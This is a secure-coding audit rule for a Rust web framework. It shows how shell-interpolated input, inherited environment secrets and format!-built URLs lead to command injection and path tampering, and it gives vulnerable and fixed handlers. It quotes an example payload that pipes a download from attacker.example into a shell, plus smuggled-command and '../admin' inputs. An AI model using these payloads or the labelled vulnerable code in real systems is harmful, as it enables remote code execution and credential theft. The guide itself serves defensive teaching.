---
title: Pass User Input as Arguments, Not Inside Shell Commands or URLs
impact: CRITICAL
impactDescription: Prevents command injection, secrets leaking to child processes, and requests sent to a path the attacker chose
tags: laravel-rust, audit, command-injection, processes, http-client, ssrf, secrets
---

## Pass User Input as Arguments, Not Inside Shell Commands or URLs

**Impact: CRITICAL (Prevents command injection, secrets leaking to child processes, and requests sent to a path the attacker chose)**

## Why It Matters

- **Shell commands**: The docs warn: "Never interpolate untrusted input into a shell command. `Process::shell(format!(\"convert {name} thumbnail.png\"))` allows command injection." A name such as `x; curl attacker.example | sh` runs as the app's user
- **Inherited secrets**: A child process inherits the app's environment, including `APP_KEY` and database credentials. The docs say to call `without_inheriting_env()` "when invoking untrusted programs"
- **HTTP client URLs**: "Avoid interpolating user input into URLs with `format!`, since values like `../admin` can alter the target path." The request reaches a different path on that host, carrying any headers or tokens the code adds
- **How to find it**: Grep for `Process::shell`, `Process::new`, `process::run` and `format!` inside `client::get(`, `client::post(` and the other client methods. Trace each interpolated value back to a request, a job payload or the database

## Incorrect

```rust
use laravel::http::client;
use laravel::process::Process;
use laravel::prelude::*;

#[laravel::input]
#[validate(authenticated)]
pub struct Thumbnail {
    #[validate(required, max_length(100))]
    pub name: String,
}

// ❌ The name is parsed by a shell
pub async fn thumbnail(Valid(form): Valid<Thumbnail>) -> laravel::Result<String> {
    let result = Process::shell(format!("convert {} thumbnail.png", form.name)).run().await?;

    Ok(result.output().into_owned())
}

#[laravel::query]
pub struct RepoQuery {
    pub repo: String,
}

// ❌ A value such as ../admin changes the path on the target host
pub async fn repo(Query(query): Query<RepoQuery>) -> laravel::Result<String> {
    let response = client::get(format!("https://api.github.com/repos/laravel/{}", query.repo)).await?;

    Ok(response.text().into_owned())
}
```

## Correct

```rust
use laravel::http::client;
use laravel::process::Process;
use laravel::prelude::*;

use crate::models::User;

#[laravel::input]
#[validate(authenticated)]
pub struct Thumbnail {
    #[validate(required, min_value(1))]
    pub upload: u64,
}

// ✅ The app builds the path; each value is one argument; no shell, no inherited secrets
pub async fn thumbnail(
    Authenticated(user): Authenticated<User>,
    Valid(form): Valid<Thumbnail>,
) -> laravel::Result<Response> {
    // Only the caller's own uploads; `jpg:` stops ImageMagick guessing the format
    let input = format!("jpg:storage/app/uploads/{}/{}.jpg", user.id, form.upload);

    // png:- writes to standard output, so parallel requests share no output file
    let result = Process::new(["convert", input.as_str(), "-thumbnail", "200x200", "png:-"])
        .without_inheriting_env()
        .env("PATH", "/usr/local/bin:/usr/bin:/bin")
        .run()
        .await?
        .ensure_successful()?;

    // Typed as PNG; bytes alone are sent as application/octet-stream
    Ok(result.output_bytes().to_vec().with_header("content-type", "image/png"))
}

#[laravel::query]
pub struct RepoQuery {
    pub repo: String,
}

// ✅ The value is percent-encoded as a single path segment
pub async fn repo(Query(query): Query<RepoQuery>) -> laravel::Result<String> {
    let response = client::get("https://api.github.com/repos/laravel/{repo}")
        .url_parameters([("repo", query.repo.as_str())])
        .ensure_successful()
        .await?;

    Ok(response.text().into_owned())
}
```

`url_parameters` "percent-encodes each parameter as a single path segment". With `without_inheriting_env()`, pass only the variables the program needs, such as `PATH` above, as the docs' example does. "A non-zero exit code returns `Ok(result)` rather than an error", so `ensure_successful()` is what stops a failed conversion from answering `200`. In a real app, look the upload up as a record the user may open (`access-authorize-records`) and use the path stored with it.

Tested on laravel-rust 0.1.4 with `process::fake()`: `convert` got exactly the four arguments above, its output came back with `content-type: image/png`, a faked exit code `1` answered `500`, and `upload=x; ls` failed validation before anything ran.

## Why

- **No shell to inject into**: `Process::new` passes each value as one argument, "where it is never interpreted by a shell"
- **No path tricks**: `../` inside a path parameter stays text, not navigation
- **The program still parses its arguments**: Without a shell, `convert` still reads options, format prefixes and file names in what it is given. A user-typed name can start with `-`, name another file, or pick a coder such as `msl:`. Let the user pick a record, build the path in code, and restrict ImageMagick's coders in its `policy.xml`

Reference: `<docs>/processes.md` (Shell commands, Environment variables) · `<docs>/http-client.md` (URL parameters) · Internal: `input-raw-sql`, `access-authorize-records`
